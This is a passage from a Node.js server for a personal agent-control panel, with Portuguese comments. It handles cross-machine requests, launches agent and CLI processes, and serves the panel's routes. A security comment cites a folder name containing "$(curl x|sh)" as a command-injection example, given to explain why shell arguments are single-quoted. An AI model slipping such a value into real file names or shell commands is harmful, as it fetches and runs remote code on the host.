          console.error(`[federação] pedido de MVP sem MVP, ignorado (${p.projeto})`)
          continue
        }
        const nomeMvp = String(pedido.nome || '').replace(/\s+/g, ' ').trim().slice(0, 300)
        const criterios = (Array.isArray(pedido.criterios) ? pedido.criterios : [])
          .slice(0, 40)
          .map((c) => ({
            texto: String(c?.texto || '').replace(/\s+/g, ' ').trim().slice(0, 300),
            feito: c?.feito === true,
          }))
          .filter((c) => c.texto)
        if (!nomeMvp && !criterios.length) {
          console.error(`[federação] MVP vazio, ignorado (${p.projeto}): apagar não é pedido remoto`)
          continue
        }
        /* Campo vazio não apaga o que já existe: quem manda só o nome está
           renomeando, não jogando fora os critérios. Apagar tem que ser gesto
           declarado, e este caminho não oferece um. */
        const antesMvp = estadoMvp.mvp || {}
        gravarFramework(dir, {
          ...estadoMvp,
          mvp: {
            ...antesMvp,
            nome: nomeMvp || antesMvp.nome || '',
            criterios: criterios.length ? criterios : (antesMvp.criterios || []),
          },
        })
        console.error(`[federação] MVP de ${p.projeto} definido por ${p.de || 'outra máquina'}: `
          + `"${(nomeMvp || antesMvp.nome || '').slice(0, 60)}", ${criterios.length || (antesMvp.criterios || []).length} critério(s)`)
        continue
      }

      if (acao.startsWith('sincronia-')) {
        /* CC-447: puxar e enviar na máquina de lá, com um clique daqui.
           O motor é o mesmo `sincronia.mjs` que o botão local usa, e as travas
           dele valem inteiras: não commita, recusa com arquivo solto, e roda o
           gate antes de enviar. Decidir aqui, do lado que executa, é a mesma
           doutrina do modo e da trava — quem pede está do outro lado da rede e
           não sabe sequer se a pasta é um repositório. */
        const S = await import('./sincronia.mjs')
        const qual = acao.slice('sincronia-'.length)
        const r = qual === 'puxar' ? await S.puxar(dir)
          : qual === 'enviar' ? await S.enviar(dir)
            : await S.sincronizar(dir)
        /* Falha aqui é comum e ESPERADA (arquivo solto, as duas máquinas
           divergiram, gate vermelho), e cada uma tem uma frase própria. Ela vai
           inteira para o log, porque este é o único lugar onde alguém vê por
           que o clique não fez efeito: a fila não devolve resposta a quem
           pediu. */
        console.error(`[federação] ${acao} em ${p.projeto}, a pedido de ${p.de || 'outra máquina'}: `
          + (r?.ok ? `ok${r.etapa ? ` (${r.etapa})` : ''}` : `recusado — ${r?.erro || 'sem motivo'}`))
        continue
      }

      if (acao === 'recado') {
        /* CC-434: a única ação que não MEXE em nada — ela só entrega texto.
           Vira uma linha em `docs/.recados.json` deste projeto, e quem lê é o
           hook do Routia, na próxima ferramenta que o agente daqui usar.
           É o mesmo caminho de um recado entre duas sessões da mesma máquina:
           o que mudou é de onde ele veio.

           Import tardio de propósito, como o resto deste laço: recado é o caso
           raro, e carregar o motor a cada ciclo de 30s seria pagar sempre pelo
           que quase nunca acontece. */
        const R = await import('./recados.mjs')
        const texto = String(p.texto || '').trim().slice(0, 600)
        if (!texto) {
          console.error(`[federação] recado sem texto, ignorado (${p.projeto})`)
          continue
        }
        /* Tipo desconhecido vira aviso em vez de recusar o recado inteiro:
           perder a mensagem por causa do rótulo dela é o lado errado de errar,
           e `enviar` LANÇA em tipo inválido, o que mataria o ciclo. O catálogo
           é conferido aqui, do lado que executa, pela mesma razão que o modo e
           a trava são. */
        const tipo = R.TIPOS[p.tipo] ? p.tipo : 'aviso'
        /* `arquivo: null` fixo: ele é caminho, e caminho vindo da rede é
           justamente a entrada que este laço nunca aceita. */
        const r = R.enviar(dir, {
          de: p.de || 'outra-maquina', para: p.para || 'todos', tipo, texto, arquivo: null,
        })
        console.error(`[federação] recado entregue em ${p.projeto}, de ${p.de || 'outra máquina'} `
          + `para ${r.para}: ${texto.slice(0, 60)}${texto.length > 60 ? '…' : ''}`)
        continue
      }

      console.error(`[federação] ação desconhecida, pedido ignorado: ${acao} (${p.projeto})`)
    } catch (e) {
      console.error(`[federação] pedido falhou (${p.projeto}): ${e?.message || e}`)
    }
  }
}

const CACHE_PROJETOS = { em: 0, dado: null }

const THREE_CACHE = new Map() // CC-1063: os dois arquivos do three.js, lidos uma vez
const send = (res, code, body, type = 'application/json') => {
  res.writeHead(code, { 'content-type': type, 'cache-control': 'no-store' })
  res.end(typeof body === 'string' ? body : JSON.stringify(body))
}

/* CC-1138: lê GET /dados do programa da fila do PC (~/.claude/fila/painel.mjs). Ele recusa Host diferente de
   127.0.0.1:4777, e por isso a porta nunca sai da máquina: quem vê é a tela do painel, atrás do login.
   Desligado, sobe ele uma vez por minuto no máximo, sem janela. */
let filaPcSubiuEm = 0
async function filaPc() {
  const prog = path.join(casaClaude(), 'fila', 'fila.mjs')
  if (!fs.existsSync(prog)) return { existe: false }
  const ler = () => new Promise((ok) => {
    const q = http.get({ host: '127.0.0.1', port: 4777, path: '/dados', timeout: 8000 }, (r) => {
      let b = ''
      r.on('data', (c) => { b += c })
      r.on('end', () => { try { ok(r.statusCode === 200 ? JSON.parse(b) : null) } catch { ok(null) } })
    })
    q.on('error', () => ok(null))
    q.on('timeout', () => { q.destroy(); ok(null) })
  })
  let d = await ler()
  if (!d && Date.now() - filaPcSubiuEm > 60000) {
    filaPcSubiuEm = Date.now()
    spawn(process.execPath, [prog, 'painel'], { detached: true, stdio: 'ignore', windowsHide: true }).unref()
    await new Promise((r) => setTimeout(r, 2500))
    d = await ler()
  }
  return d ? { existe: true, ...d } : { existe: true, erro: 'o programa da fila não respondeu, e foi pedido para ele subir' }
}

/** Junta o corpo, com teto contra payload absurdo, e devolve o JSON. */
const comCorpo = (req, res, max, fn) => {
  let body = ''
  req.on('data', (c) => {
    body += c
    if (body.length > max) req.destroy()
  })
  req.on('end', () => {
    try {
      send(res, 200, { ok: true, ...fn(JSON.parse(body)) })
    } catch (e) {
      send(res, 400, { ok: false, error: String(e.message || e) })
    }
  })
}

/** Igual ao `comCorpo`, para quando o que responde devolve promessa. */
const comCorpoAsync = async (req, res, max, fn) => {
  try {
    send(res, 200, { ok: true, ...(await fn(JSON.parse(await corpoDoPedido(req, max)))) })
  } catch (e) {
    if (!res.headersSent && !res.destroyed) send(res, 400, { ok: false, error: String(e.message || e) })
  }
}

/** Texto dele na conversa do arquiteto sem pergunta aberta: continuar, ou virar pedido no backlog. Nunca um agente solto. */
async function seguirArquiteto(id, cwd, texto) {
  acrescentarGate(id, { tipo: 'dele', texto })
  const emObra = (() => { try { return obraRodando(cwd) } catch { return false } })()
  // CC-1068: "regra: ..." ou "geral: ..." vira regra do Regente, não item do backlog; o passo seguinte já a obedece
  const R = await import('./regente.mjs')
  const regra = R.ehRegra(texto)
  if (regra) {
    const g = R.aprender(cwd, regra.texto, { geral: regra.geral })
    if (!g.ok) return { evento: acrescentarGate(id, { tipo: 'sistema', texto: `Não anotei a regra: ${g.erro}.` }) }
    if (!emObra) dispararArquiteto(cwd, id, ['--passo'])
    return { evento: acrescentarGate(id, { tipo: 'sistema', texto: `Regra anotada (${regra.geral ? 'geral' : path.basename(cwd).replace(/^(VPS|PC)_/i, '')}): ${g.linha.replace(/^- /, '')}. Vale a partir do próximo passo.` }) }
  }
  if (emObra) return { evento: acrescentarGate(id, { tipo: 'sistema', texto: 'Anotado. O robô está no meio de uma obra neste projeto; quando terminar, o arquiteto continua.' }) }
  let virou = null
  if (!/^\s*(pode\s+)?(continu|segu|vai|manda ver|ok|beleza)/i.test(texto) && texto.trim().length >= 12) {
    const Bk = await import('./backlog.mjs'); const arq = Bk.caminhoPadrao(cwd)
    virou = Bk.acrescentar({ prefixo: Bk.prefixoDoProjeto(Bk.ler(arq).itens, cwd), natureza: 'PED', area: 'tela', tamanho: 'M', estado: 'B1', origem: 'felipe',
      intencao: texto.replace(/\s+/g, ' ').slice(0, 140), citacao: texto, pronto: `${texto.slice(0, 300)} (pedido dele na conversa do arquiteto)`, conferir: 'dele:ele confere na revisão' }, arq).id
  }
  const log = path.join(os.homedir(), 'logs', `arquiteto-${id}.log`)
  fs.mkdirSync(path.dirname(log), { recursive: true })
  const fd = fs.openSync(log, 'a')
  const filho = spawn(process.execPath, [fileURLToPath(new URL('./arquiteto.mjs', import.meta.url)), '--pasta', cwd, '--passo', '--avisar', id], { cwd, detached: true, stdio: ['ignore', fd, fd] })
  filho.on('error', () => { /* o log diz */ }); filho.unref(); fs.closeSync(fd)
  return { evento: acrescentarGate(id, { tipo: 'sistema', texto: virou ? `Anotado como pedido seu (${virou}). O arquiteto segue a partir dele.` : 'Anotado. O arquiteto segue para o próximo passo.' }) }
}
/** Há obra do robô (arquiteto ou maestro) rodando nesta pasta? */
function obraRodando(cwd) {
  const r = spawnSync('pgrep', ['-f', `(arquiteto|maestro)\\.mjs --pasta ${cwd}`], { encoding: 'utf8' })
  return Boolean(String(r.stdout || '').trim())
}

/* CC-867: a resposta dele a uma pergunta do arquiteto, por botão ou escrita.
   Grava a escolha no diário da ficha, mostra na conversa e chama o próximo
   passo do arquiteto, que sobe solto (a proposta leva cerca de 1 minuto). */
/* #produto: sobe o arquiteto solto (o passo leva cerca de 1 minuto), com o log em ~/logs. `modo` são os argumentos
   do modo: ['--passo'], ['--executar', ficha] ou ['--juntar', ficha]. */
function dispararArquiteto(cwd, id, modo) {
  const log = path.join(os.homedir(), 'logs', `arquiteto-${id}.log`)
  fs.mkdirSync(path.dirname(log), { recursive: true })
  const fd = fs.openSync(log, 'a')
  const filho = spawn(process.execPath, [fileURLToPath(new URL('./arquiteto.mjs', import.meta.url)), '--pasta', cwd, ...modo, '--avisar', id], { cwd, detached: true, stdio: ['ignore', fd, fd] })
  filho.on('error', () => { /* sem node, o log diz */ })
  filho.unref(); fs.closeSync(fd)
}
async function responderArquiteto(id, ficha, escolha, extra = null) {
  const cab = lerCabecalhoGate(id)
  const cwd = cab?.cwd
  if (!cwd) throw new Error('esta conversa não tem pasta de projeto')
  // a resposta só vale vinda da conversa do arquiteto: de outra (micro tarefa) o próximo passo sairia no lugar errado
  if (!String(cab.titulo || '').startsWith('Arquiteto · ')) throw new Error('esta não é a conversa do arquiteto: responda na conversa "Arquiteto · ..."')
  /* CC-1068: texto dele que abre com "regra:" ou "geral:" vira regra do Regente. Sozinho, não é escolha (a pergunta segue
     aberta); no campo extra de uma escolha, a regra vale ALÉM da resposta, que continua sendo a escolha. */
  const R = await import('./regente.mjs')
  const sozinho = typeof escolha === 'string' ? R.ehRegra(escolha) : null
  const regra = sozinho || R.ehRegra(extra)
  if (regra) {
    const g = R.aprender(cwd, regra.texto, { geral: regra.geral })
    const aviso = g.ok ? `Regra anotada (${regra.geral ? 'geral' : path.basename(cwd).replace(/^(VPS|PC)_/i, '')}): ${g.linha.replace(/^- /, '')}. Vale a partir do próximo passo.` : `Não anotei a regra: ${g.erro}.`
    if (sozinho) { acrescentarGate(id, { tipo: 'dele', texto: String(escolha) }); return { evento: acrescentarGate(id, { tipo: 'sistema', texto: `${aviso} A pergunta segue aberta: escolha uma opção.` }) } }
    acrescentarGate(id, { tipo: 'sistema', texto: aviso })
  }
  const Ar = await import('./arquiteto.mjs')
  // CC-902: com o array de rótulos marcados a separação por vírgula não é preciso (rótulo com vírgula)
  const fechada = Ar.responder(cwd, String(ficha || ''), Array.isArray(escolha) ? escolha : String(escolha || ''))
  acrescentarGate(id, { tipo: 'dele', texto: Array.isArray(escolha) ? escolha.join(', ') : String(escolha) })
  /* CC-885: o "sim" a um pedido CONSTRÓI (o robô divide, faz e confere); qualquer outra resposta segue
     para o próximo passo do arquiteto. Antes o sim só gerava mais uma pergunta, e ele respondeu 8. */
  dispararArquiteto(cwd, id, fechada.executar ? ['--executar', String(ficha)] : fechada.juntar ? ['--juntar', String(ficha)] : fechada.fazer ? ['--fazer', String(fechada.fazer)] : ['--passo'])
  return { evento: acrescentarGate(id, { tipo: 'sistema', texto: fechada.executar ? 'Anotado. O robô vai construir agora.' : fechada.juntar ? 'Anotado. Vou juntar ao projeto de verdade.' : 'Anotado. O arquiteto está pensando no próximo passo.' }) }
}

/* CC-450: o remote-control do Antigravity, irmão do que o Claude já tem.
 *
 * ⚠️ **Achado em 07/09, depois de medir: o daemon do remote-control NÃO
 * carrega pasta nenhuma, em lugar algum.** `agy remote-control start --help`
 * só tem `--name` e `--session` — nada de projeto ou diretório. Quem carrega
 * isso é o `agy` NORMAL (`--project`, `--new-project`, `--add-dir`), que é
 * outro comando, outro processo. A pasta vazia ("CLI Project") não era bug
 * de pasta errada: era a ausência de qualquer sessão do `agy` presa a uma
 * pasta enquanto o daemon respondia. No PC e no telefone dele sempre existiu
 * uma dessas duas coisas rodando (o terminal aberto à mão), e é isso que o
 * site reconhece como "o projeto" — o daemon sozinho só diz "esta máquina
 * está de pé".
 *
 * ⚠️ **O `agy` recusa rodar sem terminal de verdade.** Testado direto:
 * `agy < /dev/null` sai na hora com "bubbletea: could not open TTY". Precisa
 * de um terminal FAKE, o mesmo truque que o botão "abrir" já usa por trás
 * (`ttyd`). Aqui não tem tela pra ele aparecer, então quem faz o papel do
 * terminal é o `script` do Linux: cria um pseudo-terminal, o `agy` acha que
 * está numa tela de verdade, e fica esperando, vivo, sem ninguém digitando.
 * Testado: o processo aguenta parado, ~270MB de memória.
 *
 * ⚠️ **Ainda é hipótese, não confirmação.** O que dá pra medir DAQUI (o
 * processo sobe, fica de pé, não estoura) foi medido. O que só aparece no
 * navegador DELE (o site reconhecer o projeto certo) continua sem prova.
 *
 * ⚠️ **Precisa das duas variáveis do barramento do usuário, à mão.** O
 * comando depende de um `systemd --user` que só existe porque
 * `loginctl enable-linger` foi ligado nesta conta (feito por ele,
 * 07/09). Sem isso, `agy remote-control status` falha com "Failed to
 * connect to bus: No medium found" — e o processo deste painel, que
 * sobe como serviço do SISTEMA (não do usuário), não herda essas
 * variáveis sozinho. Medido contra o próprio serviço rodando, não
 * suposto: `systemctl show agent-cockpit.service` não traz nenhuma das
 * duas. */
const AGY_BIN = path.join(os.homedir(), '.local', 'bin', 'agy')
const envComBarramento = () => {
  const uid = process.getuid ? process.getuid() : null
  if (!uid) return process.env
  return {
    ...process.env,
    XDG_RUNTIME_DIR: `/run/user/${uid}`,
    DBUS_SESSION_BUS_ADDRESS: `unix:path=/run/user/${uid}/bus`,
  }
}
const agyRemoteControl = (args, cwd) => new Promise((resolve) => {
  execFile(AGY_BIN, args, { encoding: 'utf8', timeout: 15000, env: envComBarramento(), cwd: cwd || undefined },
    (erro, saida, erroSaida) => resolve({ ok: !erro, saida: String(saida || erroSaida || erro?.message || '').trim() }))
})
const espera = (ms) => new Promise((r) => setTimeout(r, ms))

/* A sessão do `agy` presa a uma pasta, viva num pseudo-terminal, uma de cada
 * vez (mesma regra do daemon: mata a antiga antes de abrir a nova).
 *
 * ⚠️ **Precisa morar FORA de `handler`, no escopo do módulo.** A primeira
 * versão desta variável estava declarada dentro de `handler(req, res)`, que
 * roda uma vez POR REQUISIÇÃO — então `agySessaoViva` voltava a `null` a cada
 * chamada, e `matarAgySessao()` nunca achava nada pra matar. Medido: pedir
 * "ligar" pra duas pastas seguidas deixava as DUAS sessões vivas ao mesmo
 * tempo, uma por pasta, quando a intenção era só uma por vez. Aqui em cima,
 * a variável nasce uma vez só, quando o módulo carrega. */
let agySessaoViva = null
const AGY_SESSAO_LOG = path.join(os.tmpdir(), 'agent-cockpit-agy-sessao.typescript')
const matarAgySessao = () => {
  if (!agySessaoViva) return
  try { process.kill(-agySessaoViva.pid, 'SIGTERM') } catch { /* já tinha morrido */ }
  agySessaoViva = null
}
/* ⚠️ **CC-455: sem `--project`, o Antigravity joga a sessão num balde chamado
 * "CLI Project", e ele fica vazio.** Provado pelos prints dele em 10/09 e pelo
 * arquivo em disco: `~/.gemini/config/projects/default-cli-project.json` traz
 * `"name": "CLI Project"` e nasceu em 17/08. Não é estado de erro, é o balde
 * padrão de sessão de linha de comando que não declara a qual projeto pertence.
 *
 * ⚠️ **O nome vai COM o prefixo da máquina, e a versão anterior disto estava
 * errada.** Eu tinha usado `nomeCanonico()` para mandar `cockpit` em vez de
 * `VPS_cockpit`, deduzindo dos projetos do PC dele (`vps`, `carzo`). Ele testou:
 * *"nenhum projeto cockpit"*. Depois ele apontou a pasta pela interface, e o
 * programa escreveu o arquivo sozinho com **`"name": "VPS_cockpit"`** — o nome
 * da pasta, cru. Quem nomeia é o Antigravity a partir da pasta, e a conta de
 * nome canônico deste projeto não tem nada a ver com isso.
 *
 * ⚠️ **`--project` NÃO cria projeto, e nem procura pelo nome.** Medido antes de
 * concluir: o log mostrava `SetProjectID called with projectID: ""` mesmo com o
 * nome no comando, e um arquivo criado à mão nunca foi lido (hora de acesso
 * provou). O que decide o projeto é a **pasta**, e a ligação mora no arquivo que
 * a interface escreve, com este formato:
 *
 *     { "id": "<uuid>", "name": "VPS_cockpit",
 *       "projectResources": { "resources": [ { "gitFolder": {
 *         "folderUri": "file:///home/claudedev/projetos/VPS_cockpit",
 *         "defaultBranch": "master" } } ] },
 *       "settings": {}, "isWorkspaceOnly": false }
 *
 * Então o `--project` só resolve para projeto que **já existe**, e existir quer
 * dizer ter esse arquivo. Enquanto a pasta não tiver o dela, a sessão cai no
 * balde, e é o comportamento correto do programa, não defeito nosso. */
const abrirAgySessao = (dir) => {
  matarAgySessao()
  // CC-722: só pasta de projeto (antes bastava existir)
  const alvo = dir && fs.existsSync(dir) && cwdPermitido(dir) ? dir : os.homedir()
  /* O nome da pasta CRU, que é como o Antigravity nomeia o projeto ao apontar
     para ela. Nada de `nomeCanonico()` aqui: ver o aviso acima. */
  const projeto = path.basename(alvo)
  /* CC-722, revisão de segurança: `script -qc` passa a string por um shell, e
     JSON.stringify só punha aspas DUPLAS, dentro das quais `$(...)` e crase
     ainda rodam. Uma pasta chamada "$(curl x|sh)" executaria. Aspas simples,
     com a aspa simples escapada, não interpretam nada. */
  const aspas = (s) => "'" + String(s).replace(/'/g, "'\\''") + "'"
  const args = ['-qc', projeto ? `${AGY_BIN} --project ${aspas(projeto)}` : AGY_BIN, AGY_SESSAO_LOG]
  const filho = spawn('script', args, {
    cwd: alvo,
    detached: true,
    stdio: 'ignore',
    env: envComBarramento(),
  })
  filho.unref()
  agySessaoViva = { pid: filho.pid, dir: alvo, projeto }
}

/* CC-722, revisão de segurança (30/09): o painel roda comando na máquina de
   propósito (/api/subir, remote-control, gate), então um pedido que ele não
   iniciou é execução de código. O navegador diz de onde o pedido veio
   (`Sec-Fetch-Site`): ação vinda de um SUBDOMÍNIO (testedevoo.carzo.com.br
   manda o cookie do login, porque o SameSite=Lax não separa subdomínios) ou
   de outro site é recusada, aqui dentro, sem depender da porta de senha.
   Ferramenta local (os ganchos, o `cockpit done`, curl) não manda o
   cabeçalho e segue passando. */
// as três travas puras moram em seguranca.mjs, onde o teste as confere
const pedidoDeFora = (req) => SEG.pedidoDeFora(req.headers)
const tokenIgual = SEG.tokenIgual
const cwdPermitido = (c) => SEG.cwdPermitido(c, projectsBases(), findProjects())

function handler(req, res) {
  const url = new URL(req.url, 'http://localhost')
  if (req.method !== 'GET' && req.method !== 'HEAD' && pedidoDeFora(req)) return send(res, 403, { erro: 'pedido de outro site recusado' })

  /* ===== CC-426, 30/08: o painel de 2.0 assume a RAIZ, a pedido dele ======
   *
   * Palavras dele, depois de conferir as telas: *"pode substituir o painel
   * antigo por esse por favor"*.
   *
   * Era o combinado desde 27/08, quando ele desenhou o plano em etapas:
   * *"vamos executar um plano em etapas p nao atrapalhar o funcionamento do
   * meu fluxo atual (…) talvez um cockpit 2.0 e só trocar quando estiver
   * aprovado"*. Esta linha é a aprovação virando endereço.
   *
   * ⚠️ **Nenhum painel foi apagado, e a diferença importa.** Os dois anteriores
   * continuam inteiros, servidos pelo mesmo processo, e voltar atrás é trocar
   * uma linha aqui. Apagar arquivo seria a única parte irreversível de uma
   * troca de endereço, e essa é decisão dele, não consequência automática.
   *
   * ⚠️ **Em 23/09 ele mandou apagar o `/v2`**, o painel de todo dia até 29/08:
   * *"pode deletar o cockpit V2 antigo, vamos ficar com o principal e esses
   * cockpit 2"*. O caminho de volta agora é o git, não um endereço. */
  /* ===== CC-636, 27/09: o cockpit novo assume a RAIZ, a pedido dele ======
     Palavras dele: *"podemos substituir o cockpit novo no lugar do antigo
     como principal e colocar o atual como antigo, pq esse novo já tá muito
     melhor"*. A raiz e o `/cockpit2` (endereço que ele já usa) entregam o
     novo; o de antes fica em `/antigo` (e nos endereços velhos `/novo` e
     `/v3`). Nada apagado: voltar é trocar estas linhas. O service worker não
     guarda página (`sw.js`), então o aplicativo instalado já abre o novo. */
  if (url.pathname === '/' || url.pathname === '/cockpit2' || url.pathname === '/simples') {
    return send(res, 200, fs.readFileSync(UI_COCKPIT2, 'utf8'), 'text/html; charset=utf-8')
  }
  /* CC-987, pedido dele: cada aba instalável como app separado. O mesmo painel, com manifesto próprio (nome, id e
     escopo de cada aba: escopo próprio é o que faz o Android tratar cada uma como um app). Lista em appsAbas.mjs. */
  const appAba = /^\/app\/([a-z0-9-]+)(\/|\.webmanifest)?$/.exec(url.pathname)
  if (appAba) {
    return import('./appsAbas.mjs').then((A) => {
      if (appAba[2] === '.webmanifest') {
        const m = A.manifestoDaAba(JSON.parse(fs.readFileSync(path.join(HERE, 'app.webmanifest'), 'utf8')), appAba[1])
        return m ? send(res, 200, JSON.stringify(m), 'application/manifest+json; charset=utf-8') : send(res, 404, { erro: 'aba desconhecida' })
      }
      const h = A.htmlDaAba(fs.readFileSync(UI_COCKPIT2, 'utf8'), appAba[1])
      return h ? send(res, 200, h, 'text/html; charset=utf-8') : send(res, 404, { erro: 'aba desconhecida' })
    }).catch((e) => send(res, 500, { error: String(e.message || e) }))
  }
  if (url.pathname === '/antigo' || url.pathname === '/novo' || url.pathname === '/v3') {
    return send(res, 200, fs.readFileSync(UI_V3, 'utf8'), 'text/html; charset=utf-8')
  }
  /* CC-1063: a sala de realidade virtual (docs/CC-1063.md). A página e o three.js são servidos daqui, atrás da mesma
     senha; só os dois arquivos do three.js, por nome, nunca a pasta (sem caminho montado com o que vem na URL). */
  if (url.pathname === '/vr' || url.pathname === '/vr/') {
    return send(res, 200, fs.readFileSync(path.join(HERE, 'ui_vr.html'), 'utf8'), 'text/html; charset=utf-8')
  }
  if (url.pathname === '/vendor/three/three.module.js' || url.pathname === '/vendor/three/three.core.js') {
    /* 2,1 MB que só mudam ao trocar de versão: em memória e com cache longo. `send` grava no-store pelo writeHead, que
       vence o setHeader (achado da revisão de 19/10), então aqui o cabeçalho vai direto. */
    const nome = path.basename(url.pathname)
    const corpo = THREE_CACHE.get(nome) || THREE_CACHE.set(nome, fs.readFileSync(path.join(HERE, 'vendor', 'three', nome))).get(nome)
    res.writeHead(200, { 'content-type': 'text/javascript; charset=utf-8', 'cache-control': 'public, max-age=604800, immutable' })
    return res.end(corpo)
  }
  // as peças da sala (src/vr/<nome>.js): só nome simples, sem barra nem ponto no nome, então nada sai da pasta
  const vrJs = /^\/vr\/([a-z0-9-]+)\.js$/.exec(url.pathname)
  if (vrJs) {
    const arq = path.join(HERE, 'vr', vrJs[1] + '.js')
    if (!fs.existsSync(arq)) return send(res, 404, { erro: 'peça da sala não existe' })
    return send(res, 200, fs.readFileSync(arq, 'utf8'), 'text/javascript; charset=utf-8')
  }
  if (url.pathname === '/api/vr/estado' && req.method === 'GET') {
    marcarPainelAberto() // a sala é um painel aberto: o gancho de permissão espera a resposta dele, como no painel
    return Promise.all([import('./cockpit2.mjs'), import('./vrEstado.mjs')])
      .then(async ([C, V]) => send(res, 200, V.estadoVR(await C.responder())))
      .catch((e) => send(res, 500, { erro: String(e.message || e) }))
  }
  if (url.pathname === '/graficos.js') {
    return send(res, 200, fs.readFileSync(GRAFICOS, 'utf8'), 'text/javascript; charset=utf-8')
  }

  /* CC-283: as peças que fazem o painel virar aplicativo instalável.
   *
   * Ele salvou o cockpit na tela do telefone e virou atalho de navegador, com
   * barra de endereço: *"quando eu salvo ele abre como um site só, nao como
   * app"*. Faltavam três coisas, e são estas.
   *
   * O trabalhador de fundo é servido da RAIZ de propósito: ele só governa o
   * caminho de onde foi servido, e num subcaminho o painel inteiro ficaria de
   * fora do escopo do aplicativo. */
  if (url.pathname === '/app.webmanifest') {
    return send(res, 200, fs.readFileSync(path.join(HERE, 'app.webmanifest'), 'utf8'), 'application/manifest+json; charset=utf-8')
  }
  if (url.pathname === '/sw.js') {
    return send(res, 200, fs.readFileSync(path.join(HERE, 'sw.js'), 'utf8'), 'text/javascript; charset=utf-8')
  }
  if (url.pathname === '/icone.svg') {
    return send(res, 200, fs.readFileSync(path.join(HERE, 'icone.svg'), 'utf8'), 'image/svg+xml; charset=utf-8')
  }
  if (url.pathname === '/icone-192.png' || url.pathname === '/icone-512.png') {
    res.writeHead(200, { 'content-type': 'image/png', 'cache-control': 'public, max-age=86400' })
    return res.end(fs.readFileSync(path.join(HERE, url.pathname.slice(1))))
  }
  /* A face condensada do boletim, hospedada aqui e não na Google.
     Fonte de sistema como voz do produto é o que o piso de qualidade recusa, e
     Bahnschrift só existe no Windows: em qualquer outra máquina a tela perdia
     o caráter sem ninguém notar. 18 KB servidos do próprio disco mantêm a
     promessa de funcionar offline, que buscar na rede quebraria.
     Cache longo porque o arquivo é imutável: muda de nome se mudar de face. */
  /* Vale para qualquer face do projeto, não só a primeira: o nome vem do
     caminho, mas só o nome-base, para que `/../` não vire leitura de disco
     fora daqui. */
  if (url.pathname.endsWith('.woff2')) {
    const f = path.join(HERE, path.basename(url.pathname))
    if (!fs.existsSync(f)) return send(res, 404, { error: 'fonte ausente' })
    res.writeHead(200, {
      'content-type': 'font/woff2',
      'cache-control': 'public, max-age=31536000, immutable',
    })
    return res.end(fs.readFileSync(f))
  }
  if (url.pathname === '/api/jobs') return send(res, 200, snapshot())

  // Escrita de meta pela própria página (marcar todo, anotar).
  if (url.pathname === '/api/meta' && req.method === 'POST') {
    return comCorpo(req, res, 1e6, ({ id, patch }) => {
      if (!id || typeof patch !== 'object') throw new Error('id e patch obrigatórios')
      return { meta: writeMeta(id, patch) }
    })
  }

  // Bloco de notas da máquina. Fora de /api/jobs: nota não é agente, e o
  // stream compara os jobs pra decidir se manda evento.
  if (url.pathname === '/api/notes') {
    if (req.method === 'POST') {
      /* `nova`: a nota rápida da Início (26/09). Só acrescenta no topo, sem
         reenviar a lista, para não atropelar uma edição aberta na tela Notas. */
      // CC-712: `nova` pode vir como objeto { texto, titulo, projeto } ("Salvar no projeto" do Coderoom)
      return comCorpo(req, res, 5e6, ({ notes, nova }) => (nova !== undefined
        ? (nova && typeof nova === 'object' ? acrescentarNota(nova.texto, nova.titulo || '', nova.projeto || null) : acrescentarNota(nova))
        : { notes: writeNotes(notes) }))
    }
    return send(res, 200, { notes: readNotes() })
  }

  // CC-82, a estante. Separada de /api/notes pela mesma razao que separa os
  // dois recursos: nota grava a cada tecla e vem inteira no payload; documento
  // e peca fechada, e a lista nao carrega o corpo de cada um — 500 documentos
  // no stream seriam megabytes por tique.
  if (url.pathname === '/api/docs') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 5e6, (b) => {
        if (b?.apagar) return docs.apagar(b.apagar)
        if (b?.acrescentar) return docs.acrescentar(b.acrescentar, b.linha || '')
        if (b?.publicar) return docs.publicar(b.publicar, b.projeto || process.cwd())
        return docs.gravar({ id: b?.id || null, titulo: b?.titulo, texto: b?.texto, fonte: b?.fonte })
      })
    }
    const id = url.searchParams.get('id')
    if (id) {
      const doc = docs.ler(id)
      return send(res, doc ? 200 : 404, doc || { erro: 'documento não existe' })
    }
    return send(res, 200, { docs: docs.listar() })
  }

  // Consultado só pela aba de servidores: a varredura leva ~3s e não pode
  // pesar no painel principal nem no stream.
  if (url.pathname === '/api/servers') {
    const daqui = readServers()
    /* CC-353: os servidores das OUTRAS máquinas entram na mesma lista.
       Pedido dele: *"eu quero poder ver os servidores locais do desktop etc,
       tudo que puder"*. Cada linha já carrega de onde veio, então a tela
       distingue sem precisar de duas listas.
       O que NÃO vale para os de fora: encerrar e religar. A VPS não alcança o
       PC, e um botão que parece funcionar e não faz nada é pior que botão
       nenhum. Por isso `remoto: true` viaja junto, e a tela desabilita. */
    const pacotes = lerPacotes()
    const eu = origemLocal(readConfig())
    const deFora = pacotes.flatMap((p) => (p.servidores || []).map((x) => ({
      ...x,
      remoto: true,
      origem: { id: p.maquina?.id, nome: p.maquina?.nome, idadeMs: p.idadeMs, semContato: p.semContato },
    })))
    const servers = [
      ...daqui.map((x) => ({ ...x, remoto: false, origem: { ...eu, idadeMs: 0, semContato: false } })),
      ...deFora,
    ]
    return send(res, 200, {
      servers,
      /* Só os PIDs: a página já tem a lista inteira e não precisa dela de novo.
         E só os DAQUI: `duplicados` sugere qual processo matar, e a VPS não
         alcança o PC. Passando a lista misturada, ele agruparia um servidor
         local com um remoto do mesmo projeto e apontaria para matar um PID que
         não existe nesta máquina, o que no melhor caso não faz nada e no pior
         mata outro processo com o mesmo número. */
      duplicados: duplicados(daqui).map((g) => ({
        project: g.project, kind: g.kind, manter: g.manter.pid, matar: g.matar.map((s) => s.pid),
      })),
      recentes: recentes(),
    })
  }

  // Apelido, explicação e favorito de um servidor. Some do cache na hora:
  // esperar os 15s da varredura pareceria que o texto não foi salvo.
  if (url.pathname === '/api/servidor' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, ({ chave, patch }) => {
      if (!chave || typeof patch !== 'object') throw new Error('chave e patch obrigatórios')
      const salvo = setServidor(chave, patch)
      esquecerCache()
      return { servidor: salvo }
    })
  }

  // Varre o disco atrás de pastas de projeto: só o construtor de "subir" pede.
  if (url.pathname === '/api/projetos') return send(res, 200, { projetos: projetosLancaveis() })

  /* 26/09, item 7 da tela Projetos, decisão dele: na VPS o "subir" é pelo
     endereço de teste (~/dev.sh), nunca `npm run dev` solto, que cairia nas
     portas 3000 a 3021 dos sites de cliente. A lista de nomes sai do próprio
     script, e só nome dela é aceito: nada de comando vindo da tela. */
